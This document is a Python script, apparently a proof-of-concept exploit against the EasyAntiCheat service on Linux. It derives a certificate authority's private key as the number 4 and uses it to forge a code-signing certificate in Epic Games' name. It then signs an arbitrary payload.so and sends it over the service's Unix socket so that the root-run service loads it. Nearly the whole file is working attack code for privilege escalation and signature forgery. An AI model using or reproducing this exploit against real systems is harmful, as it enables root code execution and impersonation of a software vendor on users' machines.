import os
import fcntl
import socket
import datetime
import io
from enum import IntEnum
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.serialization import pkcs7
from cryptography.hazmat.primitives.asymmetric import ec

# obtain trusted intermediate CA (lol)

with open("emudhra_G3C_chain.pem", "rb") as pemfile:
	chain_pem = pemfile.read()

g3c_chain = x509.load_pem_x509_certificates(chain_pem)
assert len(g3c_chain) == 2
g3c_cert = g3c_chain[0]
g3c_pubkey = g3c_cert.public_key()
assert isinstance(g3c_pubkey, ec.EllipticCurvePublicKey)
g3c_privkey = ec.derive_private_key(4, g3c_pubkey.curve) # ec.SECP384R1()
assert g3c_privkey.public_key() == g3c_pubkey


# sign our own codesigning leaf

leaf_key = ec.generate_private_key(ec.SECP256R1())

now = datetime.datetime.now(datetime.timezone.utc)
leaf_cert = (
	x509.CertificateBuilder()
	.subject_name(x509.Name([
		x509.NameAttribute(x509.NameOID.COUNTRY_NAME, "US"),
		x509.NameAttribute(x509.NameOID.COMMON_NAME, "Epic Games Inc."),
	]))
	.issuer_name(g3c_cert.subject)
	.public_key(leaf_key.public_key())
	.serial_number(x509.random_serial_number())
	.not_valid_before(now)
	.not_valid_after(now + datetime.timedelta(days=365))
	.add_extension(x509.ExtendedKeyUsage([
		x509.oid.ExtendedKeyUsageOID.CODE_SIGNING
	]), critical=False)
	.sign(g3c_privkey, hashes.SHA256())
)


# sign our payload

with open("payload/payload.so", "rb") as sofile:
	payload_so = sofile.read()

cms_sig = (
	pkcs7.PKCS7SignatureBuilder()
	.set_data(payload_so)
	.add_signer(leaf_cert, leaf_key, hashes.SHA256())
	.add_certificate(g3c_chain[0])
	.add_certificate(g3c_chain[1])
	.sign(
		serialization.Encoding.DER,
		[pkcs7.PKCS7Options.DetachedSignature, pkcs7.PKCS7Options.Binary]
	)
)

# epic's made up file format, this is "v0", there's also a v1 that supports a TSA sig

mfd = os.memfd_create("payload", os.MFD_ALLOW_SEALING)

with open(mfd, "wb", closefd=False) as mf:
	mf.write(payload_so)
	mf.write(cms_sig)
	mf.write(len(cms_sig).to_bytes(4, "little"))
	mf.write(b"~Code signature appended~\n")
	mfd_len = mf.tell()

# sealing is mandatory, the service checks for it (if it didn't, there'd be a nasty TOCTOU!)
fcntl.fcntl(
	mfd, fcntl.F_ADD_SEALS,
	fcntl.F_SEAL_SEAL |
	fcntl.F_SEAL_SHRINK |
	fcntl.F_SEAL_GROW |
	fcntl.F_SEAL_WRITE
)


# send it to the systemd service (which runs as root)

class EACSession:
	ADDR = b"\0easyanticheat_eos"
	MAGIC = b"EAC\0"
	PROTO_VER = 1

	class Op(IntEnum):
		IDENTIFY    = 0x03
		LOAD_MODULE = 0x05
		VERSION     = 0x07
		PASS_FD     = 0x0B
		SELF_UPDATE = 0x0D

	def __init__(self) -> None:
		self.sock = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET)

	def connect(self) -> EACSession:
		self.sock.connect(self.ADDR)
		return self

	def __enter__(self) -> EACSession:
		return self.connect()

	def call(self, op: EACSession.Op, body: bytes = b"", fd: int | None = None):
		request = [
			self.MAGIC,
			self.PROTO_VER.to_bytes(4, "little"),
			op.to_bytes(4, "little"),
			bytes(8),  # reserved/padding
			body,
		]

		ancdata = []
		if fd is not None:
			ancdata.append((
				socket.SOL_SOCKET,
				socket.SCM_RIGHTS,
				fd.to_bytes(4, "little")
			))

		self.sock.sendmsg(request, ancdata, socket.MSG_NOSIGNAL)

		res = io.BytesIO(self.sock.recv(256))
		assert res.read(4) == self.MAGIC
		assert int.from_bytes(res.read(4), "little") == self.PROTO_VER
		res_op = int.from_bytes(res.read(4), "little")
		assert res_op == op + 1
		res.read(0x8) # padding
		status = int.from_bytes(res.read(4), "little")
		return status, res.read()

	def cmd_version(self):
		status, body = self.call(self.Op.VERSION)
		assert status == 0
		assert len(body) == 8
		packed = int.from_bytes(body, "little")
		major = packed >> 32
		minor = (packed >> 16) & 0xffff
		patch = packed & 0xffff
		return f"{major}.{minor}.{patch}"

	def cmd_identify(self, product_id: str, name: str, session_id: str):
		status, body = self.call(
			self.Op.IDENTIFY,
			product_id.encode().rjust(0x40, b"\x00") + 
			name.encode().rjust(0x40, b"\x00") + 
			session_id.encode().rjust(0x40, b"\x00")
		)
		assert status == 0
		assert body == b""

	def cmd_load_module(self, fd: int, mfd_len: int, action: int = 1):
		status, body = self.call(
			self.Op.LOAD_MODULE,
			action.to_bytes(4, "little") + mfd_len.to_bytes(8, "little"),
			fd
		)
		assert len(body) == 4
		res = int.from_bytes(body, "little")
		if status != 0:
			raise Exception(f"LOAD_MODULE returned status={hex(status)} res={hex(res)}")
		assert res == 0

	def __exit__(self, exc_type, exc, tb):
		self.sock.close()

with EACSession() as eac:
	print("Service version: v" + eac.cmd_version())
	#eac.cmd_identify("fortnite2shell", "fortnite2shell", os.urandom(16).hex())  # not actually necessary
	eac.cmd_load_module(mfd, mfd_len)
